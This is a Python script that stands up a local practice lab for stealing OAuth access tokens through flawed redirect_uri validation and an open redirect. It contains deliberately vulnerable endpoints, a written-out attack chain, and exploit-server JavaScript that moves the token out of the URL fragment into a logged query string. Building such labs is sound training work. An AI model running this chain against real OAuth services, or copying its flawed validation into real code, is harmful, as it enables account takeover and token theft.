#!/usr/bin/env python3
"""
═══════════════════════════════════════════════════════════════════════════
 Lab: "Stealing OAuth access tokens via an open redirect"  (PRACTITIONER)

 Three hosts on one port (routed by Host header):
   • blog.lvh.me:4400      — the client application
   • social.lvh.me:4400    — the OAuth provider (implicit flow)
   • exploit.lvh.me:4400   — the attacker's exploit server (access log)

 The chain (exactly like the lab):
   1. The OAuth service validates redirect_uri against a whitelist (only the
      blog's origin) — BUT it does NOT normalize the path, so
      /oauth-callback/../post?postId=1 passes validation (directory traversal).
   2. The implicit flow (response_type=token) puts the access token in the
      URL FRAGMENT of the redirect — normally invisible to the server.
   3. The blog has an OPEN REDIRECT: /post/next?path=... redirects anywhere,
      including absolute URLs on other domains.
   4. Chain: /auth?...redirect_uri=<blog>/oauth-callback/../post/next?path=
      <exploit>/exploit&response_type=token → the victim's browser lands on
      the exploit server WITH the token in the fragment; the exploit script
      converts the fragment into a query string and logs it.
   5. GET /me with the stolen Bearer token → the admin's API key.
═══════════════════════════════════════════════════════════════════════════
"""

import os
import secrets

from aiohttp import web

PORT = int(os.environ.get("PORT", "4000"))
BLOG_HOST = os.environ.get("BLOG_HOST", "blog.lvh.me:4400")
SOCIAL_HOST = os.environ.get("SOCIAL_HOST", "social.lvh.me:4400")
EXPLOIT_HOST = os.environ.get("EXPLOIT_HOST", "exploit.lvh.me:4400")
CLIENT_ID = "lab-blog-client"
ADMIN_API_KEY = os.environ.get("ADMIN_API_KEY", "admin-api-key-7f3b9c")

BLOG_ORIGIN = f"http://{BLOG_HOST}"
SOCIAL_ORIGIN = f"http://{SOCIAL_HOST}"
EXPLOIT_ORIGIN = f"http://{EXPLOIT_HOST}"

SOCIAL_USERS = {"wiener": {"password": "peter", "fullname": "Peter Wiener",
                          "apikey": "wiener-api-key-000"},
                "admin": {"password": "adminpass", "fullname": "Administrator",
                          "apikey": ADMIN_API_KEY}}
SOCIAL_SESSIONS = {}   # sid -> username
ACCESS_TOKENS = {}     # token -> username
BLOG_SESSIONS = {}     # blog sid -> username
ACCESS_LOG = []


def esc(s):
    return (str(s).replace("&", "&amp;").replace("<", "&lt;")
             .replace(">", "&gt;"))


def page(body):
    return f"""<!DOCTYPE html><html><head><meta charset="utf-8">
<style>body{{font-family:Arial;margin:40px}}a{{color:#0d6e93}}</style></head><body>{body}</body></html>"""


# ── blog ───────────────────────────────────────────────────────────────────
async def blog_home(request):
    sid = request.cookies.get("blog_session")
    user = BLOG_SESSIONS.get(sid)
    if user:
        body = (f"<h1>Blog</h1><p>Logged in as <b>{esc(user)}</b>. "
                f"<a href='/logout'>Log out</a></p>")
    else:
        body = ("<h1>Blog</h1><p><a href='/social-login'>Log in with social media</a></p>")
    return web.Response(text=page(body), content_type="text/html")


async def social_login(request):
    q = (f"client_id={CLIENT_ID}&redirect_uri={BLOG_ORIGIN}/oauth-callback"
         f"&response_type=token&scope=openid%20profile%20email&nonce=12345")
    return web.HTTPFound(f"{SOCIAL_ORIGIN}/auth?{q}")


async def oauth_callback(request):
    """The blog's OAuth callback page. In the implicit flow the token lives
    in the URL FRAGMENT — the page just displays it (client-side)."""
    return web.Response(text=page(
        "<h1>OAuth callback</h1><p>The access token is in the URL fragment.</p>"),
        content_type="text/html")


async def post_next(request):
    """⚠ OPEN REDIRECT — /post/next?path=... redirects anywhere, including
    absolute URLs on other domains (the 'Next post' feature)."""
    path = request.query.get("path", "/")
    return web.HTTPFound(path)


async def blog_logout(request):
    resp = web.HTTPFound("/")
    resp.del_cookie("blog_session")
    return resp


async def submit_apikey(request):
    data = await request.post()
    key = data.get("answer", "")
    if key == ADMIN_API_KEY:
        return web.Response(text=page("<h1>Congratulations, you solved the lab!</h1>"),
                             content_type="text/html")
    return web.Response(text=page("<p>Incorrect key.</p>"), content_type="text/html")


# ── social network ─────────────────────────────────────────────────────────
async def social_auth(request):
    """Authorization endpoint (implicit flow).

    ⚠ redirect_uri IS validated against a whitelist (must start with the
    blog origin) — but the path is NOT normalized, so /../ sequences pass.
    ⚠ response_type=token puts the access token in the redirect FRAGMENT."""
    redirect_uri = request.query.get("redirect_uri", "")
    response_type = request.query.get("response_type", "code")
    scope = request.query.get("scope", "openid profile email")

    # whitelist validation — flawed: no path normalization
    if not redirect_uri.startswith(BLOG_ORIGIN + "/"):
        return web.Response(status=400, text="redirect_uri not allowed")

    sid = request.cookies.get("social_session")
    user = SOCIAL_SESSIONS.get(sid)
    if not user:
        return web.Response(status=401, text="no social session")

    if response_type == "token":
        token = secrets.token_hex(16)
        ACCESS_TOKENS[token] = user
        # the token rides in the fragment (never sent to the server)
        return web.HTTPFound(f"{redirect_uri}#access_token={token}"
                             f"&token_type=Bearer&expires_in=3600&scope={scope}")

    # code flow (normal login) — unused in the attack but part of the site
    code = secrets.token_hex(16)
    return web.HTTPFound(f"{redirect_uri}?code={code}")


async def social_login_do(request):
    data = await request.post()
    u, p = data.get("username", ""), data.get("password", "")
    if SOCIAL_USERS.get(u, {}).get("password") == p:
        sid = secrets.token_hex(16)
        SOCIAL_SESSIONS[sid] = u
        resp = web.HTTPFound("/")
        resp.set_cookie("social_session", sid, httponly=True)
        return resp
    return web.Response(status=401, text="invalid social credentials")


async def me(request):
    """Userinfo endpoint — Bearer token → profile + apikey (the trophy)."""
    authz = request.headers.get("Authorization", "")
    if not authz.startswith("Bearer "):
        return web.json_response({"error": "invalid_token"}, status=401)
    user = ACCESS_TOKENS.get(authz[len("Bearer "):])
    if not user:
        return web.json_response({"error": "invalid_token"}, status=401)
    u = SOCIAL_USERS[user]
    return web.json_response({
        "sub": user, "username": user, "fullname": u["fullname"],
        "email": f"{user}@lab.net", "apikey": u["apikey"]})


# ── exploit server ─────────────────────────────────────────────────────────
EXPLOIT_SCRIPT = """<script>
    if (!document.location.hash) {
        // (in a real browser this chain URL would be the OAuth /auth request)
    } else {
        window.location = '/?'+document.location.hash.substr(1)
    }
</script>"""


async def exploit_page(request):
    """GET /exploit — the script that converts the fragment into a query."""
    return web.Response(text=EXPLOIT_SCRIPT, content_type="text/html")


async def exploit_hit(request):
    """Every GET lands in the access log — ?access_token=... gets captured."""
    ACCESS_LOG.append(request.path_qs)
    return web.Response(text="Hello world!", content_type="text/html")


async def exploit_log(request):
    entries = "".join(f"<li>{esc(e)}</li>" for e in ACCESS_LOG)
    return web.Response(text=page(f"<h1>Access log</h1><ul>{entries}</ul>"),
                         content_type="text/html")


@web.middleware
async def exploit_log_middleware(request, handler):
    """Every request to the exploit host lands in the access log —
    ?access_token=... gets captured, exactly like the lab's exploit server."""
    if request.host.startswith("exploit") and request.path != "/log":
        ACCESS_LOG.append(request.path_qs)
    return await handler(request)


def build_app():
    app = web.Application(middlewares=[exploit_log_middleware])
    # blog
    app.router.add_get("/", blog_home)
    app.router.add_get("/social-login", social_login)
    app.router.add_get("/oauth-callback", oauth_callback)
    app.router.add_get("/post/next", post_next)          # ⚠ open redirect
    app.router.add_get("/logout", blog_logout)
    app.router.add_post("/submit-solution", submit_apikey)
    # social
    app.router.add_get("/auth", social_auth)
    app.router.add_post("/social-login-do", social_login_do)
    app.router.add_get("/me", me)
    # exploit
    app.router.add_get("/exploit", exploit_page)
    app.router.add_get("/log", exploit_log)
    return app


def main():
    print(f"[lab] blog: {BLOG_ORIGIN}  social: {SOCIAL_ORIGIN}  exploit: {EXPLOIT_ORIGIN}")
    print(f"[lab] admin api key: {ADMIN_API_KEY}")
    web.run_app(build_app(), host="0.0.0.0", port=PORT, print=None)


if __name__ == "__main__":
    main()